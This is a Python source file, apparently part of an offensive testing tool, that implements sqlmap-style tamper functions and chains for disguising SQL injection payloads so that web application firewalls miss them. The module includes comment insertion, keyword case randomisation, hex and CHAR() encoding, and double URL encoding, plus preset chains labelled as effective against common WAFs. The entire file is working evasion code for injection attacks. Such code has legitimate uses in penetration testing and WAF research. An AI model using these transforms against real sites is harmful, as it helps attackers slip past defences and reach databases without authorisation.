"""Tamper-script WAF bypass engine.

Implements sqlmap-style tamper transformations that mutate injection
payloads to evade WAF signature matching. Each tamper is a pure function
that transforms a payload string. Transformations can be chained (applied
in sequence) to combine bypass techniques — exactly as sqlmap's ``--tamper``
option chains multiple scripts.

The tampers are designed to preserve the *semantics* of the injection while
changing its *syntax* so that signature-based WAFs (which match on literal
SQL keywords, spacing, and quote patterns) do not recognize the payload.
"""
from __future__ import annotations

import random
import re
import string

# --------------------------------------------------------------------------- #
# Individual tamper transforms
# --------------------------------------------------------------------------- #


def space2comment(payload: str) -> str:
    """Replace spaces with inline comments (``/**/``).

    WAFs rarely parse ``/**/`` as whitespace inside SQL, but the database
    treats it as a space separator. This is sqlmap's most-used tamper.
    """
    return payload.replace(" ", "/**/")


def random_case(payload: str) -> str:
    """Randomize the case of SQL keywords (``SELECT`` → ``sElEcT``).

    Case-insensitive databases accept mixed-case keywords, but WAF signature
    rules that match ``SELECT`` (uppercase) will miss ``sElEcT``.
    """
    # Keywords to randomize — only the letters, preserving the word boundaries.
    keywords = [
        "SELECT", "UNION", "AND", "OR", "FROM", "WHERE", "INSERT",
        "UPDATE", "DELETE", "DROP", "TABLE", "INTO", "VALUES", "SLEEP",
        "BENCHMARK", "EXTRACTVALUE", "UPDATEXML", "CONCAT", "DUAL",
    ]
    out = payload
    for kw in keywords:
        out = re.sub(
            r"\b" + kw + r"\b",
            lambda m: "".join(
                random.choice([c.upper(), c.lower()]) for c in kw
            ),
            out,
            flags=re.IGNORECASE,
        )
    return out


def hex_encode_strings(payload: str) -> str:
    """Convert single-quoted string literals to hex literals (``'x'`` → ``0x78``).

    MySQL accepts ``0x...`` hex literals as string equivalents. WAFs that
    match on quote-breaking patterns (``' OR``) will not trigger on
    hex-encoded variants.
    """
    def _replace(match):
        s = match.group(1)
        try:
            # Only encode printable ASCII to keep the hex literal valid.
            encoded = "".join(f"{ord(c):02x}" for c in s)
            return f"0x{encoded}"
        except (ValueError, TypeError):
            return match.group(0)
    return re.sub(r"'([^'\\]*)'", _replace, payload)


def char_encode(payload: str) -> str:
    """Encode characters using ``CHAR()`` function calls.

    ``CHAR(79,82)`` is equivalent to ``OR`` in MySQL/MSSQL. WAFs that match
    on literal ``OR`` will miss the ``CHAR()`` form.
    """
    # Encode space and common SQL keywords' characters.
    # We only encode standalone spaces between SQL keywords, preserving
    # the overall structure.
    def _replace_space(match):
        return "CHAR(32)"
    # Replace spaces that appear between word characters (SQL keyword separators)
    out = re.sub(r"(?<=\w)\s(?=\w)", _replace_space, payload)
    return out


def double_url_encode(payload: str) -> str:
    """Double-encode special characters (``%`` → ``%25``).

    Some WAFs decode once and check the result; double encoding means the
    WAF sees the encoded form while the backend decodes twice.
    """
    from urllib.parse import quote
    # Quote with safe='' to encode everything, then quote again.
    return quote(quote(payload, safe=""), safe="")


def suffix_comment(payload: str) -> str:
    """Append a benign comment to the payload.

    Adds ``/*!00000*/`` after the payload — MySQL interprets the version
    comment as a no-op, but WAFs may not parse it and may treat the payload
    differently (some WAFs strip it, causing a mismatch in signature
    matching).
    """
    return payload + "/*!00000*/"


def prefix_space(payload: str) -> str:
    """Prefix the payload with a tab character.

    Some WAFs do not strip tabs before signature matching, causing the
    literal tab to break the signature. The database treats the tab as
    whitespace.
    """
    return "\t" + payload


def equals_to_space(payload: str) -> str:
    """Replace ``=`` with ``LIKE`` where appropriate (MySQL-compatible).

    ``WHERE a=1`` → ``WHERE a LIKE 1`` in MySQL. WAFs matching on ``=``
    in boolean conditions may miss the ``LIKE`` form.
    """
    # Replace = in comparison contexts (a=b, 1=1) but not in function calls
    # or string assignments.  This is conservative: only replace = between
    # digits or quoted values.
    out = re.sub(r"(?<=\d)\s*=\s*(?=\d)", " LIKE ", payload)
    out = re.sub(r"(?<=')\s*=\s*(?=')", " LIKE ", out)
    return out


def mid_comment(payload: str) -> str:
    """Insert a comment inside SQL keywords (``UNION`` → ``UN/**/ION``).

    Breaks up keyword signatures that WAFs match on.  The database
    interprets the comment as a no-op, so ``UN/**/ION`` is still ``UNION``.
    """
    keywords = [
        "UNION", "SELECT", "AND", "OR", "INSERT", "UPDATE", "DELETE",
        "FROM", "WHERE", "SLEEP", "BENCHMARK",
    ]
    out = payload
    for kw in keywords:
        # Split the keyword in the middle and insert a comment.
        # e.g. UNION → UN/**/ION
        mid = len(kw) // 2
        parts = kw[:mid], kw[mid:]
        replacement = f"{parts[0]}/**/{parts[1]}"
        out = re.sub(
            r"\b" + kw + r"\b",
            replacement,
            out,
            flags=re.IGNORECASE,
        )
    return out


# --------------------------------------------------------------------------- #
# Tamper registry
# --------------------------------------------------------------------------- #

# All available tamper transforms, keyed by name.
TAMPER_TRANSFORMS = {
    "space2comment": space2comment,
    "random_case": random_case,
    "hex_encode_strings": hex_encode_strings,
    "char_encode": char_encode,
    "double_url_encode": double_url_encode,
    "suffix_comment": suffix_comment,
    "prefix_space": prefix_space,
    "equals_to_space": equals_to_space,
    "mid_comment": mid_comment,
}

# Tamper chains that are known to be effective against common WAFs.
# Each chain is a list of tamper names applied in sequence.
TAMPER_CHAINS = {
    # Basic space obfuscation
    "space_comment": ["space2comment"],
    # Keyword case randomization + space comments
    "case_space": ["random_case", "space2comment"],
    # Mid-keyword comments + space comments (strong against keyword WAFs)
    "mid_space": ["mid_comment", "space2comment"],
    # Hex encoding + space comments (strong against quote-based WAFs)
    "hex_space": ["hex_encode_strings", "space2comment"],
    # Full chain: mid-comment + case random + space comments
    "full_bypass": ["mid_comment", "random_case", "space2comment"],
    # Double encoding for strict WAFs
    "double_encode": ["double_url_encode"],
    # CHAR() encoding + space comments
    "char_space": ["char_encode", "space2comment"],
    # All-in-one: mid-comment, case random, hex encode, space comments
    "maximum": ["mid_comment", "random_case", "hex_encode_strings",
                "space2comment"],
}


def apply_tamper(payload: str, tamper_name: str) -> str:
    """Apply a single tamper transform by name."""
    if tamper_name not in TAMPER_TRANSFORMS:
        raise ValueError(f"unknown tamper: {tamper_name}")
    return TAMPER_TRANSFORMS[tamper_name](payload)


def apply_chain(payload: str, chain_name: str) -> str:
    """Apply a named tamper chain (list of transforms) to a payload."""
    if chain_name not in TAMPER_CHAINS:
        raise ValueError(f"unknown tamper chain: {chain_name}")
    result = payload
    for tamper in TAMPER_CHAINS[chain_name]:
        result = TAMPER_TRANSFORMS[tamper](result)
    return result


def apply_chain_list(payload: str, chain: list) -> str:
    """Apply a list of tamper names (custom chain) to a payload."""
    result = payload
    for tamper in chain:
        if tamper not in TAMPER_TRANSFORMS:
            raise ValueError(f"unknown tamper: {tamper}")
        result = TAMPER_TRANSFORMS[tamper](result)
    return result


def all_tamper_names() -> list:
    return list(TAMPER_TRANSFORMS.keys())


def all_chain_names() -> list:
    return list(TAMPER_CHAINS.keys())
